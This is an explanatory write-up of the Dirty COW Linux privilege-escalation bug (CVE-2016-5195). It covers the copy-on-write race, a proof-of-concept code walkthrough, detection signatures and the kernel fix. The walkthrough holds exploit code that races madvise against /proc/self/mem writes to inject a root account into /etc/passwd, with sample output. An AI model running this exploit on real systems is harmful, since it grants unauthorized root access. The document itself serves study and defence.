# Dirty COW memory management LPE (CVE-2016-5195)

> A race in the kernel memory subsystem's copy-on-write breakage of private read-only mappings lets an unprivileged user write into read-only files and escalate to root.

## Mechanism

Dirty COW is a race condition in how the Linux memory subsystem handled the copy-on-write (COW) breakage of private read-only memory mappings. When a process maps a file `PROT_READ, MAP_PRIVATE`, the pages it sees are the shared page-cache pages of the file, mapped read-only. The first write attempt is supposed to *break COW*: the fault handler allocates a private anonymous copy, points the PTE at that copy, and then performs the write there, never touching the file's page cache.

!!! note
    The invariant the kernel must uphold is: **a write that reaches the file's page-cache page can only do so after a fresh writable PTE for a private copy has been installed.** Dirty COW breaks this. When a write is requested through `get_user_pages()` (used by `/proc/self/mem` and `ptrace`), the kernel first faults the page in writably (`faultin_page` -> `handle_mm_fault`). `do_wp_page` marks the COW page dirty but the page table walk in `follow_page_mask` then re-checks the write permission and, if the PTE is still read-only, loops and retries with `FOLL_WRITE`. A second thread calling `madvise(MADV_DONTNEED)` on the same address concurrently tears down the just-broken mapping. On the retry, the fault is re-resolved as a *read* fault, handing back the original **page-cache page** (read-only and shared), and `get_user_pages` then writes the attacker's bytes straight into the page cache of the read-only file. No on-disk write and no permission check ever occurs against the file's mode bits.

The bug existed since roughly Linux 2.6.22 (2007) and was fixed on 18 October 2016.

## Walkthrough

The canonical PoC (`dirtyc0w.c`) runs two racing threads against a file the user can read but not write (e.g. a setuid binary or `/etc/passwd`).

```c
// 1. Open the read-only target and mmap it PRIVATE.
int f = open("/etc/passwd", O_RDONLY);
fstat(f, &st);
char *map = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, f, 0);

// 2. Thread A: repeatedly discard the private COW copy.
void *madviseThread(void *arg) {
    for (int i = 0; i < 100000000; i++)
        madvise(map, 100, MADV_DONTNEED);
}

// 3. Thread B: repeatedly write through /proc/self/mem at the
//    offset of the bytes we want to change.
void *procselfmemThread(void *arg) {
    int fd = open("/proc/self/mem", O_RDWR);
    for (int i = 0; i < 100000000; i++) {
        lseek(fd, (off_t)map + offset, SEEK_SET);
        write(fd, str, strlen(str));   // attacker bytes
    }
}
```

Writing through `/proc/self/mem` forces the kernel down the `get_user_pages(FOLL_WRITE)` path, which is what makes the race reachable from userspace. The two threads race `MADV_DONTNEED` against the COW-break retry; on a successful interleaving the write lands in the page cache.

??? example "Expected result"
    ```
    $ ls -l /etc/passwd
    -rw-r--r-- 1 root root 1239 ... /etc/passwd
    $ ./dirtyc0w /etc/passwd 'firefart:...:0:0:...:/root:/bin/bash\n'
    mmap 7f...
    madvise 0
    procselfmem 1200000000
    $ head -1 /etc/passwd
    firefart:...:0:0:...:/root:/bin/bash
    ```
    The read-only file's cached contents now contain an attacker-controlled root account. The change lives in the page cache (and is observed by other readers) without ever passing a write-permission check.

## Detection

- A non-root process opening `/proc/self/mem` `O_RDWR` and issuing tight `write()` loops, concurrent with high-frequency `madvise(MADV_DONTNEED)` on a file-backed private mapping, is a strong signature.
- Auditd rules on `madvise`/`ptrace`/`/proc/*/mem` write access, or unexpected modifications to the page cache of read-only system files, surface exploitation attempts.

## Mitigation

Fixed by Linus Torvalds in commit `19be0eaffa3ac7d8eb6784ad9bdbc7d67ed8e619` (Oct 2016), which adds a `FOLL_COW` flag so the GUP retry can distinguish a genuinely-broken COW page (validated against the PTE dirty bit) from a re-faulted read, closing the race window. Patch and rebuild, or apply distribution backports.

## References

- [Dirty COW (CVE-2016-5195) - official site](https://dirtycow.ninja/)
- [Dirty COW VulnerabilityDetails wiki](https://github.com/dirtycow/dirtycow.github.io/wiki/VulnerabilityDetails)
- [mm: remove gup_flags FOLL_WRITE games from __get_user_pages() (fix commit)](https://github.com/torvalds/linux/commit/19be0eaffa3ac7d8eb6784ad9bdbc7d67ed8e619)
